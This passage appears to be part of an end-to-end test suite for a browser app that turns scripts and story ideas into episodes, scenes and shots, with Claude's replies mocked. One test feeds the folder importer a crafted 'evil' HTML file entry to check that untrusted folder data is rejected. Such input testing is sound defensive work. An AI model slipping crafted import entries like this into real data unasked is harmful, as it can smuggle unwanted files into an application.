    })()], 'scan.pdf', { type: 'application/pdf' })`;
    answers(p, { text: 'INT. ROOM\nPage one to fifteen.', last_page: 15, pages: 20 }, { hold: true });
    await open('pdf', pdf);
    await p.until('filmWork.pdf?.next === 16 && filmWork.run?.done === 15', 'the second part of the PDF');
    assert(p.asked.at(-1).includes('about 20 pages: roughly $0.7') && p.asked.at(-1).includes('Opus 5.6'), 'the question with the price: ' + p.asked.at(-1));
    await p.click('#filmStopBtn');
    await claudeDone(p, 'the PDF to stop');
    same(await text(), 'INT. ROOM\nPage one to fifteen.', 'the pages that were read');
    answers(p, { text: 'The end.', last_page: 20, pages: 20 });
    await press(p, '.film-script', '✨ Go on with page 16 of the PDF');
    await claudeDone(p, 'the end of the PDF');
    same([await text(), await p.js('filmWork.pdf')], ['INT. ROOM\nPage one to fifteen.\n\nThe end.', null], 'the whole text');
    const [a, , b] = p.kie.claude;
    same([a.messages[0].content[0].type, a.messages[0].content[0].source.media_type, atob(a.messages[0].content[0].source.data).slice(0, 8), a.messages[0].content[0].cache_control, a.messages[0].content[1].text, a.output_config.effort, b.messages[0].content[1].text],
      ['document', 'application/pdf', '%PDF-1.7', { type: 'ephemeral' }, 'Copy page 1 to page 15.', 'low', 'Copy page 16 to page 20.'], 'what was sent for the PDF');

    // text in an old font
    await field(p, '.film-script', 'The script', 'vd;d Ntz;Lk; cdf;F? mk;kh NghapUf;fhq;f. ehd; tPl;Ly ,y;y. eP vq;f ,Uf;f?');
    await p.until(`document.querySelector('.film-script-note.film-warn')?.textContent.includes('Unicode')`, 'the warning about the old font');

    // several episodes: by the headings, free; else where Claude says
    const calls = p.kie.claude.length;
    await field(p, '.film-script', 'The script', 'A series\n\nEpisode 1: The call\nIt rings.\n\nEpisode 2: The door\nIt opens.');
    await press(p, '.film-script', 'Split into episodes');
    await p.until(`document.querySelectorAll('.film-split .film-found').length === 2`, 'two parts');
    same([await p.js(`[...document.querySelectorAll('.film-split .film-found b')].map(b => b.textContent)`), p.kie.claude.length - calls], [['1. Episode 1: The call', '2. Episode 2: The door'], 0], 'the parts, and calls to Claude');
    await field(p, '.film-script', 'The script', 'One.\nTwo.\nThree.\nFour.');
    await press(p, '.film-script', 'Split into episodes');
    await p.until(`testToasts.some(t => t.includes('does not name its episodes'))`, 'the question for the number of parts');
    await p.js(`document.querySelector('.film-script input[type=number]').value = 2`);
    answers(p, { parts: [{ title: 'Start', first_line: 1 }, { title: 'End', first_line: 3 }] });
    await press(p, '.film-script', 'Split into episodes');
    await p.until(`document.querySelectorAll('.film-split .film-found').length === 2 && !filmWork.run`, 'the parts of Claude');
    await press(p, '.film-split', 'Make 2 episodes');
    await p.until(`document.querySelectorAll('.film-row').length === 2`, 'the list of episodes');
    same((await stored(p, 'episodes')).map(e => [e.title, e.script.text]).sort(), [['End', 'Three.\nFour.'], ['Start', 'One.\nTwo.']], 'the episodes with their scripts');
  },

  // the story check, its fixes and Undo; a second episode; films in which nobody speaks
  async 'film-check'(p) {
    await scriptFilm(p);
    const two = { ...FOUND, scenes: FOUND.scenes.slice(0, 2) };
    answers(p, two, sceneFacts(1, 2), FIRST_SHOTS, { shots: [madeShot({ action: 'Ravi runs.', cast: ['Ravi'], view: 'Down the street' })] });
    await press(p, '.film-script', '✨ Read the script');
    await claudeDone(p, 'the reading');
    await press(p, '.film-outline', 'Use this');
    await p.until('filmState.episode.scenes.length > 0', 'the scenes');
    await press(p, '.film-next', '✨ Write the shots of scene 1');
    await claudeDone(p, 'scene 1');
    await press(p, '.film-next', '✨ Write the shots of scene 2');
    await claudeDone(p, 'scene 2');
    const before = await p.js('JSON.stringify(filmState.episode.scenes.map(s => s.shots))');

    answers(p, { problems: [
      { scene: 1, shot: 2, role: 'doctor', problem: 'The question is closed too early.', suggestion: 'Let her not answer.' }, { scene: 1, shot: 0, role: 'editor', problem: 'It drags.', suggestion: 'Drop the first shot.' },
      { scene: 2, shot: 1, role: 'editor', problem: 'No end.', suggestion: 'Add a shot of his face.' }, { scene: 1, shot: 3, role: 'composer', problem: 'Too much.', suggestion: 'Silence here.' },
      { scene: 9, shot: 1, role: 'editor', problem: 'x', suggestion: 'x' }] });
    await press(p, '.film-next', '✨ Check the story');
    await claudeDone(p, 'the story check');
    same(await p.js(`[...document.querySelectorAll('.film-advice li')].map(li => [li.querySelector('button').textContent, li.querySelector('b').textContent, li.querySelector('input')?.checked ?? null])`),
      [['Shot 1.2', 'Script Doctor', true], ['Scene 1', 'Editor', true], ['Shot 2.1', 'Editor', true], ['Shot 1.3', 'Composer', null]], 'the list');
    const asked = p.kie.claude.at(-1).messages[0].content.map(c => c.text).join('\n');
    assert(asked.includes('1.2 | 4 s | question | tension 6 | Medium.') && asked.includes('Meena: "யாரு இது?"') && asked.includes('Ravi (not seen): "நான்தான், அக்கா."'), 'the shots as Claude reads them: ' + asked.slice(-900));
    await p.click('.film-advice li:nth-child(2) input');
    await p.js(`(() => { const t = document.querySelector('.film-advice li:nth-child(1) textarea'); t.value = 'Let her look away.'; t.dispatchEvent(new Event('input')); })()`);
    await filmSaved(p);
    await p.reload();
    await p.until(`filmReady && document.querySelectorAll('.film-advice li').length === 4`, 'the list after a reload');
    await p.shot('film-check');

    // two scenes, a call for each; the numbers are those of the shots, and pictures stay
    await p.js(`filmState.episode.scenes[0].shots[1].startFrame = { blobId: 'mine', name: 'mine.png' }`);
    answers(p, { remove: [3], shots: [{ place: 'replace', number: 2, ...madeShot({ action: 'She looks away.', dialogue: [spokenLine()] }) }] }, { remove: [], shots: [{ place: 'after', number: 1, ...madeShot({ action: 'His face.', cast: ['Ravi'] }) }] });
    await press(p, '.film-advice', '✨ Fix the ticked (2)');
    await claudeDone(p, 'the fixes');
    same(await p.js(`[filmState.episode.scenes.map(s => s.shots.map(x => x.action)), filmState.episode.scenes[0].shots[1].startFrame.blobId, document.querySelectorAll('.film-advice li').length, $('filmUndoText').textContent]`),
      [[['Meena sits. The phone rings.', 'She looks away.'], ['Ravi runs.', 'His face.']], 'mine', 2, '1 shot changed, 1 new, 1 removed.'], 'the shots after the fixes');
    const fix = p.kie.claude.at(-2), told = fix.messages[0].content[1].text;
    assert(told.includes('- Shot 2: Let her look away. (Problem: The question is closed too early.)') && !told.includes('Drop the first shot') && told.includes('"number":3') && fix.system.includes('Make these changes and no others'), 'what Claude was told to change: ' + told.slice(-600));
    same(await p.js(`filmHints(filmState.film, filmState.episode).filter(h => h.kind === 'missing').map(h => h.text)`), ['In the script, but not in the shots: RAVI (V.O.): “Naan dhaan, Akka.”'], 'a line that went with its shot is missed');
    await p.click('#filmUndoBtn');
    await p.until(`document.querySelectorAll('.film-advice li').length === 4`, 'the list after Undo');
    same(await p.js(`JSON.stringify(filmState.episode.scenes.map(s => s.shots.map(x => ({ ...x, startFrame: null }))))`), before, 'the shots after Undo');

    // Stop, and shots that are moved while Claude thinks: nothing is changed
    answers(p, { hold: true });
    await press(p, '.film-advice', '✨ Fix the ticked (2)');
    await p.click('#filmStopBtn');
    await claudeDone(p, 'Claude to stop');
    const order = 'filmState.episode.scenes[0].shots.map(s => s.id)', shots = await p.js(order);
    await p.js(`(() => { const ask = enhanceAsk; enhanceAsk = async () => { enhanceAsk = ask; filmState.episode.scenes[0].shots.reverse(); return { remove: [1], shots: [] }; }; })()`);
    await press(p, '.film-advice', '✨ Fix the ticked (2)');
    await claudeDone(p, 'the refused fix');
    assert(await p.js(`testToasts.at(-1).includes('so nothing was changed')`), 'the message about moved shots: ' + await p.js('testToasts.at(-1)'));
    same([await p.js(order), await p.js(`document.querySelectorAll('.film-advice li').length`)], [shots.reverse(), 4], 'shots that were moved while Claude was at work');

    // the second episode knows the people, and has no speech
    await p.js(`document.querySelector('.film-setup').open = true`);
    await field(p, '.film-setup', 'What it is', 'Several');
    await p.until(`!!document.querySelector('.film-back')`, 'the episode of the series');
    await press(p, '.film-episode', '← All episodes');
    await p.until(`!!document.querySelector('.film-episodes')`, 'the list of episodes');
    await press(p, '.film-episodes', '+ Episode');
    await p.until(`filmState.episode?.title === 'Part 2' && !!document.querySelector('.film-script')`, 'the second episode');
    await field(p, '.film-setup', 'Speech', 'Nobody');
    await field(p, '.film-script', 'The script', 'INT. LIVING ROOM - NIGHT\nMEENA\nWho?');
    answers(p, { ...two, scenes: [{ title: 'Again', first_line: 1 }] }, sceneFacts(1), { shots: [madeShot({ dialogue: [spokenLine()] })] });
    await press(p, '.film-script', '✨ Read the script');
    await claudeDone(p, 'the second script');
    assert(JSON.stringify(p.kie.claude.at(-2).messages).includes('- Ravi. Who: Her brother.'), 'Claude was not told who is in the film');
    await press(p, '.film-outline', 'Use this');
    await p.until('filmState.episode.scenes.length > 0', 'the scenes');
    await press(p, '.film-next', '✨ Write the shots of scene 1');
    await claudeDone(p, 'the shots without speech');
    same(await p.js(`[filmState.film.cast.map(m => m.outfits.length), filmState.film.places.length, filmState.film.places[0].views.length, filmState.film.props.length, state.chars.length, filmState.episode.scenes[0].shots[0].dialogue, filmHints(filmState.film, filmState.episode).some(h => h.kind === 'missing')]`),
      [[2, 1], 2, 2, 1, 2, [], false], 'nobody and nothing twice, no line, and none is missed');
    assert(p.kie.claude.at(-1).system.includes('Nobody speaks in this film, and there is no narrator.'), 'the rules for a film without speech');
  },

  // the copy in the save folder: written in turn, still readable after a failed write, and enough to open the film elsewhere
  async 'film-folder'(p) {
    if (p.base.startsWith('file:')) return 'not used when opened as a file';
    await p.js(`window.showDirectoryPicker = () => navigator.storage.getDirectory(); chooseFolder()`);
    await smallFilm(p, 'தவறிய அழைப்பு');
    const copies = () => p.js(`filmCopies().then(list => Promise.all(list.map(async c => [c.name, JSON.parse(await c.file.text())]))).then(list => list.sort((a, b) => a[0] < b[0] ? -1 : 1))`);
    // a copy that the app has begun by itself is waited for
    const copyNow = async () => { await p.js('filmSave()'); await p.js(`filmState.copy.tried = 0; filmCopyDue(true).then(() => navigator.locks.request('kie-film-copy', () => {}))`); };
    await copyNow();
    const [name, data] = (await copies()).sort((a, b) => b[1].savedAt - a[1].savedAt)[0];
    assert(/^தவறிய-அழைப்பு_.{6}\.[ab]\.json$/.test(name), 'the name of the copy: ' + name);
    same([data.film.title, data.episodes.length, data.characters.map(c => c.name), data.files.length, await p.js('filmState.copy.missing')], ['தவறிய அழைப்பு', 1, ['Meena'], 1, []], 'the first copy');
    await field(p, '.film-scene-body', 'Title', 'Second');
    await copyNow();
    await field(p, '.film-scene-body', 'Title', 'Third');
    await copyNow();
    const titles = async () => (await copies()).map(([, d]) => d.episodes[0].scenes[0].title).sort();
    same([(await copies()).map(([n]) => n.slice(-7)), await titles()], [['.a.json', '.b.json'], ['Second', 'Third']], 'the two files');
    // a write that breaks off takes away the older file only
    await p.js(`window.realWrite = FileSystemFileHandle.prototype.createWritable; FileSystemFileHandle.prototype.createWritable = async () => { throw new Error('disk full'); }`);
    await field(p, '.film-scene-body', 'Title', 'Fourth');
    await copyNow();
    await p.until(`$('filmSaved').textContent.includes('disk full')`, 'the reason in the bar');
    assert((await titles()).includes('Third'), 'a failed write took the last good copy');
    await p.js(`FileSystemFileHandle.prototype.createWritable = realWrite`);
    await copyNow();
    await p.until(`$('filmSaved').textContent.includes('Copy in the save folder')`, 'the copy to work again');

    // a browser that has never seen the film, with the same folder
    const before = await p.js('JSON.stringify([filmState.film.cast, filmState.film.places, filmState.episode.scenes])');
    await p.js(`(async () => {
      for (const s of ['films', 'episodes', 'files']) await filmTx(s, 'readwrite', tx => tx.objectStore(s).clear());
      for (const s of ['blobs', 'characters']) await dbClear(s);
      filmState.film = filmState.episode = null;
    })()`);
    await p.reload();
    await p.until(`!!document.querySelector('.film-empty')`, 'the empty tab');
    await p.click('#filmFolderBtn');
    await p.until(`!!document.querySelector('.film-folder .film-row')`, 'the film in the list');
    await press(p, '.film-folder .film-row', 'Open');
    await p.until(`filmState.episode?.scenes[0]?.title === 'Fourth'`, 'the film from the folder');
    same(await p.js('JSON.stringify([filmState.film.cast, filmState.film.places, filmState.episode.scenes])'), before, 'the film from the folder');
    same(await p.js('state.chars.map(c => c.name)'), ['Meena'], 'its character');
    await press(p, '.film-tabs', 'Library: people, places, things');
    await p.js(`document.querySelector('.film-sub img').scrollIntoView()`);
    await p.until(`!!document.querySelector('.film-sub img').naturalWidth`, 'the picture of the outfit');

    // the film is here and in the folder: the user decides
    await p.js(`filmState.film.title = 'Changed here'; filmTouch(filmState.film); filmSave()`);
    const take = answer => p.js(`(async () => { window.confirm = text => { window.asked = text; return ${answer}; }; const [data] = await filmInFolder(); data.film = { ...data.film, title: 'Old copy', updatedAt: 5 }; data.episodes.forEach(e => { e.updatedAt = 5; }); return [await filmTakeIn(data, 'the folder'), (await filmGet('films', data.film.id)).title]; })()`);
    same([await take(false), await take(true)], [['kept', 'Changed here'], ['replaced', 'Old copy']], 'keeping and replacing');
    assert(await p.js(`asked.includes('Here: last changed') && asked.includes('In the folder: last changed')`), 'the two dates');
    // a list from the folder may name only files in the four folders of the app
    same(await p.js(`filmCopies().then(async ([copy]) => {
      const missing = await filmTakeInFiles({ files: [{ id: 'evil', path: 'films/' + copy.name, size: copy.file.size, mime: 'text/html' }] });
      return [copy.file.size > 100, missing, await dbGet('blobs', 'evil') || null];
    })`), [true, 0, null], 'a file outside the four folders');
  },

  // from an idea to a script: nothing of Claude is in the story before "Use this", and what is finished stays
  async 'film-story'(p) {
    p.expectErrors();
    const open = level => p.js(`document.querySelector('.film-step[data-level="${level}"]').open = true`);
    const step = level => `.film-step[data-level="${level}"]`;
    const run = async (scope, button, what, ...replies) => {
      answers(p, ...replies);
      await press(p, scope, button);
      await claudeDone(p, what);
    };
    const takeAndUse = async (level, what, proposal) => {
      await open(level);
      await run(step(level), '✨ Give 3 ideas', what, { proposals: [proposal] });
      await press(p, step(level), 'Take all of idea 1');
      await press(p, step(level) + ' .film-draft', 'Use this');
    };
    const sent = b => b.system + '\n' + b.messages[0].content.map(c => c.text).join('\n');
    const story = expression => p.js(`(() => { const s = filmState.film.story, e = filmState.episode, f = filmState.film; return ${expression}; })()`);
    const premise = n => ({ promise: 'Promise ' + n, who: 'Who ' + n, wants: 'Wants ' + n, against: 'Against ' + n, stake: 'Stake ' + n, ending: 'Ending ' + n });
    const person = (name, more) => ({ name, who: 'A nurse.', looks: '27, long hair.', sound: 'Low.', want: 'Sleep.', need: 'To forgive.', fear: 'Silence.', secret: 'She never called back.', wrong_belief: 'It was her fault.', change: 'She answers.', speech: 'Chennai, short words.', ...more });
    const beat = (name, tension, episode = 1) => ({ episode, name, text: name + ' happens.', tension });
    const planned = (title, beatNo, more) => ({ title, place: 'Living room', place_description: '', place_layout: '', time: 'night', light: 'one lamp', wants: 'Rest.', turn: title + ' changes.', learns: 'She lives alone.', summary: title + ' summary.', sides: 'Meena left.', tension: 4, beat: beatNo, cast: [{ name: 'Meena', outfit: 'Usual' }], ...more });
    const line = (do_, number, text_ = '', kind = 'question') => ({ do: do_, number, kind, text: text_, knows: 'nobody' });
    const page = (words, changes = [], note = '') => ({ text: 'INT. LIVING ROOM - NIGHT\n\n' + words, note, ledger_changes: changes });

    await openFilmTab(p);
    await p.click('#filmNewBtn');
    await press(p, '.film-tabs', 'Story');
    await press(p, '.film-room', 'An idea');
    await field(p, '.film-room', 'Length', 'A short');
    await field(p, '.film-room', 'Planned length', '1:00');
    await field(p, '.film-room', 'Your idea', 'A nurse gets a call from her dead mother.');
    same(await p.js(`[...document.querySelectorAll('.film-step')].map(x => [x.dataset.level, x.open])`), [['premise', true], ['people', false], ['beats', false], ['scenes', false]], 'the steps, the first one open');

    // questions, then three ideas; one field of the second one is taken into the first
    await run(step('premise'), '✨ Ask me first', 'the questions', { questions: ['Is it a ghost?', 'How old is she?', 'Where?', 'A fourth'] });
    same(await p.js(`document.querySelectorAll('.film-questions .film-field').length`), 3, 'at most three questions');
    await field(p, '.film-questions', 'Is it a ghost?', 'No, a recording.');
    await run(step('premise'), '✨ Give 3 ideas', 'the ideas', { proposals: [premise(1), premise(2), premise(3)] });
    const asked = p.kie.claude.at(-1);
    assert(sent(asked).includes('<idea>\nA nurse gets a call') && sent(asked).includes('Is it a ghost?\n→ No, a recording.') && !sent(asked).includes('How old is she?') && sent(asked).includes('Planned length of each: 1:00.') && sent(asked).includes('Write in: English.'), 'what Claude is told: ' + sent(asked).slice(-600));
    same(await story('[s.promise, s.premise.ending, f.logline]'), ['', '', ''], 'nothing is in the story before "Use this"');
    await press(p, step('premise'), 'Take all of idea 1');
    await press(p, step('premise'), 'Take from idea 2: How it ends');
    await filmSaved(p);
    await p.reload();
    await p.until(`filmReady && document.querySelectorAll('.film-idea').length === 3`, 'the ideas and the draft after a reload');
    await press(p, step('premise') + ' .film-draft', 'Use this');
    same(await story('[s.promise, s.premise.who, s.premise.ending, f.logline, !!s.ask.premise, s.versions.length]'), ['Promise 1', 'Who 1', 'Ending 2', 'Promise 1', false, 1], 'the premise that was taken');

    await takeAndUse('people', 'the people', { people: [person('Meena'), person('Ravi')] });
    await p.until('filmState.film.story.people.length === 2', 'the people');
    same(await story(`[f.cast.map(m => m.name), s.people.map(x => x.wrongBelief), state.chars.map(c => c.name + ': ' + c.desc).sort()]`), [['Meena', 'Ravi'], ['It was her fault.', 'It was her fault.'], ['Meena: 27, long hair.', 'Ravi: 27, long hair.']], 'the people, and their saved characters');
    await takeAndUse('beats', 'the beats', { beats: [beat('Home', 3), beat('The call', 7), beat('The answer', 9)] });
    same(await story('[s.beats.map(b => b.name + b.tension), e.targetSeconds]'), [['Home3', 'The call7', 'The answer9'], 60], 'the beats');
    await takeAndUse('scenes', 'the scenes', { scenes: [planned('Home', 1, { place_description: 'Small.', place_layout: 'Door right.' }), planned('The call', 2), planned('Balcony', 3, { place: 'Balcony' })] });
    same(await story(`[e.scenes.map(x => x.title), e.scenes.map(x => f.places.find(q => q.id === x.placeId).name), e.scenes.map(x => x.castIds.length), e.scenes[1].beatId === s.beats[1].id, e.scenes.map(x => x.text).join('')]`),
      [['Home', 'The call', 'Balcony'], ['Living room', 'Living room', 'Balcony'], [1, 1, 1], true, ''], 'the scenes of the episode');

    // one page first: it waits for "Use this"
    await run('.film-pages', '✨ Write the pages of scene 1', 'the first page', page('Meena drops her bag.\n\nMeena\nஎன்ன நாள் இது.', [line('open', 0, 'Who calls at night?'), line('open', 0, 'The cracked phone', 'setup')], 'It needs a phone.'));
    const first = p.kie.claude.at(-1);
    assert(sent(first).includes('Come in late and leave early.') && sent(first).includes('speaks like this: Chennai, short words.') && sent(first).includes('<next_scene>\nThe call.') && first.messages[0].content[0].cache_control, 'what Claude is told for a page: ' + sent(first).slice(-500));
    same(await story('[e.scenes[0].text, s.ledger.length, !!e.scenes[0].pages, e.script.text]'), ['', 0, true, ''], 'the page is a proposal');
    await press(p, '.film-page:nth-child(1)', 'Use this');
    same(await story('[e.scenes[0].text.includes("drops her bag"), e.scenes[0].pages, s.ledger.map(x => x.text), e.script.text === e.scenes[0].text]'), [true, null, ['Who calls at night?', 'The cracked phone'], true], 'the page in the story, and in the script box');

    // the others: the answer for scene 3 is cut off, scene 2 stays
    await run('.film-pages', '✨ Write the pages of the other 2 scenes', 'the other pages', page('Meena\nஅம்மா?', [line('close', 1), line('remind', 2)]), { blocks: ['{'], stop: 'max_tokens' });
    same(await story('[!!e.scenes[1].pages, e.scenes[2].pages, testToasts.at(-1).includes("Scene 3")]'), [true, null, true], 'the finished page stays');
    const third = sent(p.kie.claude.at(-1));
    assert(third.includes('<the_page_before_ends>') && third.includes('அம்மா?') && third.includes('1. setup: The cracked phone') && !third.includes('question: Who calls'), 'scene 3 knows the page that waits: ' + third.slice(-600));
    await filmSaved(p);
    await p.reload();
    await p.until(`filmReady && !!document.querySelector('.film-page-new')`, 'the page that waits, after a reload');
    await press(p, '.film-page:nth-child(2)', 'Use this');
    same(await story('[s.ledger[0].closes === e.scenes[1].id, s.ledger[1].reminders.length, e.script.text.split("INT.").length]'), [true, 1, 3], 'the ledger, and two pages in the script box');

    // back to the version before: text only
    await p.js(`document.querySelector('.film-versions').open = true`);
    await press(p, '.film-versions', 'Go back');
    await p.until('filmState.episode.scenes[1].text === ""', 'the version before');
    same(await story('[s.ledger[0].closes, s.versions[0].note, e.script.text === e.scenes[0].text]'), ['', 'going back', true], 'what went back');

    // the user's own words in the script box are not replaced unasked, and going back brings them back
    await press(p, '.film-tabs', 'Scenes and shots');
    await p.js(`document.querySelector('.film-script').open = true`);
    await field(p, '.film-script', 'The script', 'My own words');
    await press(p, '.film-tabs', 'Story');
    await run('.film-page:nth-child(2)', '✨ Write', 'scene 2 again', page('Meena\nஅம்மா, நீயா?'));
    p.asked.length = 0;
    await press(p, '.film-page:nth-child(2)', 'Use this');
    assert(p.asked.some(t => t.includes('script box of this episode holds other text')), 'the question about the script box: ' + p.asked);
    await press(p, '.film-versions', 'Go back');
    await p.until('filmState.episode.script.text === "My own words"', 'the own words again');

    // shots, then another page: the shots are marked as older
    await press(p, '.film-tabs', 'Scenes and shots');
    await p.click('.film-scene-line');
    await run('.film-scene-ai', '✨ Write the shots', 'the shots', FIRST_SHOTS);
    assert(sent(p.kie.claude.at(-1)).includes('<open_questions>\n- Who calls at night?'), 'the shots know the open questions');
    await press(p, '.film-tabs', 'Story');
    await p.js(`document.querySelector('.film-page:nth-child(1) details').open = true`);
    await field(p, '.film-page:nth-child(1)', 'The page', 'INT. LIVING ROOM - NIGHT\n\nShe does not come home.');
    await p.js('document.activeElement.blur()');
    same(await story('[e.scenes[0].stale, filmHints(f, e).some(h => h.kind === "stale")]'), [true, true], 'the shots are older than the page');

    // new scenes in the place of scenes with shots: asked, and "Undo" brings them back
    await open('scenes');
    await run(step('scenes'), '✨ Give 3 ideas', 'other scenes', { proposals: [{ scenes: [planned('Only one', 1)] }] });
    await press(p, step('scenes'), 'Take all of idea 1');
    p.asked.length = 0;
    await press(p, step('scenes') + ' .film-draft', 'Use this');
    assert(p.asked.some(t => t.includes('with their 3 shots')), 'the question before scenes are replaced: ' + p.asked);
    same(await story('e.scenes.length'), 1, 'the new scenes');
    await p.click('#filmUndoBtn');
    await p.until(`document.querySelectorAll('.film-scene-step').length === 3`, 'the scenes after Undo, drawn again');
    same(await story('e.scenes.map(x => x.shots.length)'), [3, 0, 0], 'their shots are back');

    await open('scenes');
    await run(step('scenes'), '✨ Join places', 'places to join', { moves: [{ scene: 3, place: 'Living room' }, { scene: 1, place: 'Living room' }, { scene: 9, place: 'Nowhere' }] });
    same(await p.js(`document.querySelectorAll('.film-moves .film-join').length`), 1, 'only a move that changes something');
    await press(p, '.film-moves', 'Use this');
    same(await story('e.scenes[2].placeId === e.scenes[0].placeId'), true, 'the joined place');

    // a long film: the scenes come some at a time, and what came stays
    await field(p, '.film-room', 'Length', 'An episode');
    await open('scenes');
    await run(step('scenes'), '✨ Plan the scenes', 'the first scenes', { scenes: [planned('A', 1)], done: false }, { blocks: ['{'], stop: 'max_tokens' });
    same(await story('[s.ask["scenes:" + e.id].draft.map(x => x.title), !!s.ask["scenes:" + e.id].done, document.querySelector(".film-go-on").hidden]'), [['A'], false, false], 'the part that came');
    await run(step('scenes'), '✨ Go on', 'the other scenes', { scenes: [planned('B', 2)], done: true });
    assert(sent(p.kie.claude.at(-1)).includes('1. A. A summary. (beat 1)'), 'Claude is told what is planned');
    same(await story('[s.ask["scenes:" + e.id].draft.map(x => x.title), document.querySelector(".film-go-on").hidden]'), [['A', 'B'], true], 'the whole list');

    // a story read out of the scenes, a book sorted, and the next episode
    await field(p, '.film-room', 'Start from', 'A script that is ready');
    await run('.film-room-start', '✨ Read the story out of the script', 'the story', { ...premise(9), people: [person('Meena', { want: 'To know.' }), person('Nobody')], beats: [beat('Read beat', 5)], tensions: [{ scene: 1, tension: 8 }, { scene: 7, tension: 2 }],
      ledger: [{ kind: 'secret', text: 'The recording', opens: 1, reminders: [2], closes: 0, knows: 'viewer' }, { kind: 'question', text: 'Nowhere', opens: 9, reminders: [], closes: 0, knows: 'nobody' }] });
    same(await story('s.promise'), 'Promise 1', 'still a proposal');
    await press(p, '.film-read', 'Use this');
    await p.until('filmState.episode.scenes[0].tension === 8 && !filmState.film.story.ask.read', 'what was read');
    same(await story('[s.promise, s.people.map(x => x.want), s.beats.map(b => b.name), s.ledger.map(x => [x.text, x.kind, x.reminders.length])]'), ['Promise 9', ['To know.'], ['Read beat'], [['The recording', 'secret', 1]]], 'the story that was read');
    await field(p, '.film-room', 'Start from', 'A book');
    await run('.film-room-start', '✨ What to keep, join and drop', 'the book', { keep: ['The call'], join: ['Two nurses'], drop: ['The dog'] });
    same(await p.js(`document.querySelectorAll('.film-book .film-found').length`), 3, 'keep, join and drop');
    await field(p, '.film-room', 'Start from', 'The next episode');
    await press(p, '.film-room-start', '+ Another episode');
    await p.until(`filmState.film.episodeIds.length === 2 && filmState.episode.id === filmState.film.episodeIds[1] && !!document.querySelector('.film-step[data-level="beats"]')`, 'the next episode');
    await open('beats');
    await run(step('beats'), '✨ Give 3 ideas', 'its beats', { proposals: [{ beats: [beat('Morning after', 4)] }] });
    const next = sent(p.kie.claude.at(-1));
    assert(next.includes('<open_lines>\n- secret: The recording') && next.includes('Beats of episode 2 only'), 'what the next episode is told: ' + next.slice(-500));
    await press(p, step('beats'), 'Take all of idea 1');
    await press(p, step('beats') + ' .film-draft', 'Use this');
    same(await story('[s.beats.length, s.beats[1].episodeId === e.id, f.kind]'), [2, true, 'series'], 'the beats of the second episode');

    for (const name of ['FILM_ASK_SCHEMA', 'FILM_PART_SCHEMA', 'FILM_PAGE_SCHEMA', 'FILM_READOUT_SCHEMA', 'FILM_BOOK_SCHEMA', 'FILM_JOIN_SCHEMA', 'FILM_LEVEL_SCHEMA.premise', 'FILM_LEVEL_SCHEMA.people', 'FILM_LEVEL_SCHEMA.beats', 'FILM_LEVEL_SCHEMA.scenes']) checkSchema(await p.js(name), name);

    // everything open, with long words: nothing sticks out on a computer or a phone
    await p.js(`(() => {
      const long = 'Averyveryverylongwordwithoutanyspace'.repeat(4), { film, episode } = filmState, s = film.story;
      s.promise = long;
      episode.scenes = [{ ...filmNewScene(long), summary: long, text: long + ' and more words' }, { ...filmNewScene('Two'), pages: { id: 'x', text: long, note: long, sent: [long], ledger: [{ do: 'close', number: 1, keep: true }] } }];
      s.ledger = [{ ...filmNewEntry(), text: long, opens: episode.scenes[0].id }];
      s.ask.premise = { id: 'i', proposals: [1, 2, 3].map(() => filmIdea('premise', { promise: long, who: 'x' })), draft: filmIdea('premise', { promise: long }), questions: [{ q: long, a: long }], qid: 'q' };
      filmRender();
      for (const d of document.querySelectorAll('.film-room details')) d.open = true;
    })()`);
    const outside = width => `[...document.querySelectorAll('#filmWorkspace *, .topbar *')].filter(el => el.getClientRects().length && (el.getBoundingClientRect().right > ${width} + 0.5 || el.getBoundingClientRect().left < -0.5)).map(el => el.tagName + '.' + el.className + '#' + el.id).slice(0, 5)`;
    for (const [size, w, h, mobile] of [['computer', 1366, 860, false], ['phone', 412, 915, true]]) {
      await p.size(w, h, mobile);
      for (const [i, place] of ['#filmWorkspace', '.film-step[data-level="premise"] .film-ideas', '.film-step[data-level="premise"] .film-draft', '.film-pages', '.film-ledger'].entries()) {
        await p.js(`applyTheme('${i % 2 ? 'light' : 'dark'}'); document.querySelector('${place}').scrollIntoView({ block: 'start' })`);
        if (SHOTS) await sleep(150);
        await p.shot(`story-${size}-${i}`);
      }
      same([await p.js('innerWidth'), await p.js(outside(w))], [w, []], `parts of the Story room that stick out on the ${size}`);
    }
  },

  // a book sorted on the first press, leads and new outfits, own people and scenes, the page before from another reel,
  // the ledger as a table with bars and hints, the story checked and fixed, a cold reader, and reading aloud
  async 'film-story-checks'(p) {
    const sent = b => b.system + '\n' + b.messages[0].content.map(c => c.text).join('\n');
    const step = level => `.film-step[data-level="${level}"]`;
    const open = part => p.js(`document.querySelector('${part}').open = true`);
    const run = async (scope, button, what, ...replies) => {
      answers(p, ...replies);
      await press(p, scope, button);
      await claudeDone(p, what);
    };
    const story = expression => p.js(`(() => { const s = filmState.film.story, e = filmState.episode, f = filmState.film; return ${expression}; })()`);
    const premise = { promise: 'Who calls Meena?', who: 'Meena', wants: 'Sleep', against: 'The phone', stake: 'Her mind', ending: 'She answers' };
    const person = (name, lead) => ({ name, lead, who: 'A nurse.', looks: '27.', sound: 'Low.', want: 'Sleep.', need: '', fear: '', secret: '', wrong_belief: '', change: '', speech: 'Short words.' });
    const planned = (title, more) => ({ title, place: 'Living room', place_description: 'Small.', place_layout: 'Door right.', time: 'night', light: 'one lamp', wants: 'Rest.', turn: title + ' changes.', learns: '', summary: title + ' summary.', sides: '', tension: 4, beat: 0, cast: [{ name: 'Meena', outfit: 'Usual' }], ...more });
    const page = (words, changes = []) => ({ text: 'INT. LIVING ROOM - NIGHT\n\n' + words, note: '', ledger_changes: changes });
    const FIRST_PAGE = 'The last picture of reel one.';

    await openFilmTab(p);
    await p.click('#filmNewBtn');
    await press(p, '.film-tabs', 'Story');
    await press(p, '.film-room', 'A book, a story or a real event');
    await field(p, '.film-room', 'Length', 'A reel');
    await field(p, '.film-room', 'The text of the book', 'Nine pages about a nurse.');

    // one press: what to keep, join and drop first, then the ideas made with it
    await run(step('premise'), '✨ Give 3 ideas', 'the book, then the ideas', { keep: ['The call'], join: ['Two nurses'], drop: ['The dog'] }, { proposals: [premise] });
    same(p.kie.claude.length, 2, 'two questions from one press');
    assert(sent(p.kie.claude.at(-1)).includes('<keep_join_drop>\nkeep: The call'), 'the ideas are made from the sorted text: ' + sent(p.kie.claude.at(-1)).slice(-500));
    same(await p.js(`document.querySelectorAll('.film-book .film-found').length`), 3, 'the list is shown');
    await press(p, step('premise'), 'Take all of idea 1');
